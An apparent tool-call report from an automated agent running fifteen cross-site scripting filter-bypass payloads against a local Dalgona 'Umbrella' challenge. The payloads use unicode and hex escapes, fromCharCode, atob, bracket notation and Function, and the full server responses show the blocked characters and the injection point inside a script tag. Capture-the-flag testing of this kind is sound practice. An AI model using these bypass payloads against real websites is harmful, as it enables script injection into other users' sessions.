# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-2
- **Identifier**: page_name_unicode_escape_xss
- **Call ID**: 3EU8bkl21Cq3BkyNbklGrbVyxyb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32846
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page?name=\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053)
    /page?name=\u0061\u006c\u0065\u0072\u0074\u0028\u0058\u0053\u0053\u0029
    /page?name=\u0061\u006c\u0065\u0072\u0074\u0028\u0027\u0058\u0053\u0053\u0027\u0029
    /page?name=alert\u0028\u0027XSS\u0027\u0029
    /page?name=\x61\x6c\x65\x72\x74\x28\x27XSS\x27\x29
    /page?name=String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41)
    /page?name=top.alert(top.atob('WFNT'))
    /page?name=self[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
    /page?name=window[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
    /page?name=this[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
    /page?name=globalThis[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
    /page?name=[\u0061\u006c\u0065\u0072\u0074][0](\u0058\u0053\u0053)
    /page?name=(alert)(\u0058\u0053\u0053)
    /page?name={alert:\u0058\u0053\u0053}.alert
    /page?name=new+Function(\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053))()
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 15
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/15] /page?name=\x61\x6c\x65\x72\x74\x28\x27XSS\x27\x29 -> Status: 200, Size: 817 bytes
[info] [4/15] /page?name=alert\u0028\u0027XSS\u0027\u0029 -> Status: 200, Size: 817 bytes
[info] [7/15] /page?name=top.alert(top.atob('WFNT')) -> Status: 200, Size: 817 bytes
[info] [6/15] /page?name=String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41) -> Status: 200, Size: 817 bytes
[info] [8/15] /page?name=self[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053) -> Status: 200, Size: 817 bytes
[info] [9/15] /page?name=window[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053) -> Status: 200, Size: 817 bytes
[info] [10/15] /page?name=this[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053) -> Status: 200, Size: 817 bytes
[info] [11/15] /page?name=globalThis[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053) -> Status: 200, Size: 817 bytes
[info] [12/15] /page?name=[\u0061\u006c\u0065\u0072\u0074][0](\u0058\u0053\u0053) -> Status: 200, Size: 817 bytes
[info] [1/15] /page?name=\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053) -> Status: 200, Size: 1049 bytes
[info] [15/15] /page?name=new+Function(\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053))() -> Status: 200, Size: 817 bytes
[info] [2/15] /page?name=\u0061\u006c\u0065\u0072\u0074\u0028\u0058\u0053\u0053\u0029 -> Status: 200, Size: 1059 bytes
[info] [3/15] /page?name=\u0061\u006c\u0065\u0072\u0074\u0028\u0027\u0058\u0053\u0053\u0027\u0029 -> Status: 200, Size: 1071 bytes
[info] [14/15] /page?name={alert:\u0058\u0053\u0053}.alert -> Status: 200, Size: 1031 bytes
[info] [13/15] /page?name=(alert)(\u0058\u0053\u0053) -> Status: 200, Size: 1026 bytes
[info] === Batch Request Summary ===
[info] Total: 15, Success: 15, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Request #14: Found keyword 'XSS' in response
[info] Request #13: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1023811550.txt
[info] === Batch HTTP Request Results ===
Total Requests: 15
Successful: 15
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=\x61\x6c\x65\x72\x74\x28\x27XSS\x27\x29
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=alert\u0028\u0027XSS\u0027\u0029
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=top.alert(top.atob('WFNT'))
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41)
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'C'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #8 ---
Path: /page?name=self[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '['</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #9 ---
Path: /page?name=window[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '['</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #10 ---
Path: /page?name=this[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '['</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #11 ---
Path: /page?name=globalThis[\u0061\u006c\u0065\u0072\u0074](\u0058\u0053\u0053)
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'T'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #12 ---
Path: /page?name=[\u0061\u006c\u0065\u0072\u0074][0](\u0058\u0053\u0053)
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:20 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '['</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053)
Status: 200
Size: 1049 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:21 GMT
Content-Length: 1049


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = "\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053)"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 10:04:21 GMT
   6 | Content-Length: 1049


--- Request #15 ---
Path: /page?name=new+Function(\u0061\u006c\u0065\u0072\u0074(\u0058\u0053\u0053))()
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:21 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'F'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=\u0061\u006c\u0065\u0072\u0074\u0028\u0058\u0053\u0053\u0029
Status: 200
Size: 1059 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:21 GMT
Content-Length: 1059


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = "\u0061\u006c\u0065\u0072\u0074\u0028\u0058\u0053\u0053\u0029"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 10:04:21 GMT
   6 | Content-Length: 1059


--- Request #3 ---
Path: /page?name=\u0061\u006c\u0065\u0072\u0074\u0028\u0027\u0058\u0053\u0053\u0027\u0029
Status: 200
Size: 1071 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:21 GMT
Content-Length: 1071


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = "\u0061\u006c\u0065\u0072\u0074\u0028\u0027\u0058\u0053\u0053\u0027\u0029"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 10:04:21 GMT
   6 | Content-Length: 1071


--- Request #14 ---
Path: /page?name={alert:\u0058\u0053\u0053}.alert
Status: 200
Size: 1031 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:21 GMT
Content-Length: 1031


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = "{alert:\u0058\u0053\u0053}.alert"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 10:04:21 GMT
   6 | Content-Length: 1031


--- Request #13 ---
Path: /page?name=(alert)(\u0058\u0053\u0053)
Status: 200
Size: 1026 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:04:21 GMT
Content-Length: 1026


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = "(alert)(\u0058\u0053\u0053)"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 10:04:21 GMT
   6 | Content-Length: 1026



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=\x61\x6c\x65\x72\x74\x28\x27XSS\x2...   200      817       
[info] 4      /page?name=alert\u0028\u0027XSS\u0027\u0029        200      817       
[info] 7      /page?name=top.alert(top.atob('WFNT'))             200      817       
[info] 6      /page?name=String.fromCharCode(97,108,101,114...   200      817       
[info] 8      /page?name=self[\u0061\u006c\u0065\u0072\u007...   200      817       
[info] 9      /page?name=window[\u0061\u006c\u0065\u0072\u0...   200      817       
[info] 10     /page?name=this[\u0061\u006c\u0065\u0072\u007...   200      817       
[info] 11     /page?name=globalThis[\u0061\u006c\u0065\u007...   200      817       
[info] 12     /page?name=[\u0061\u006c\u0065\u0072\u0074][0...   200      817       
[info] 1      /page?name=\u0061\u006c\u0065\u0072\u0074(\u0...   200      1049      
[info] 15     /page?name=new+Function(\u0061\u006c\u0065\u0...   200      817       
[info] 2      /page?name=\u0061\u006c\u0065\u0072\u0074\u00...   200      1059      
[info] 3      /page?name=\u0061\u006c\u0065\u0072\u0074\u00...   200      1071      
[info] 14     /page?name={alert:\u0058\u0053\u0053}.alert        200      1031      
[info] 13     /page?name=(alert)(\u0058\u0053\u0053)             200      1026      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
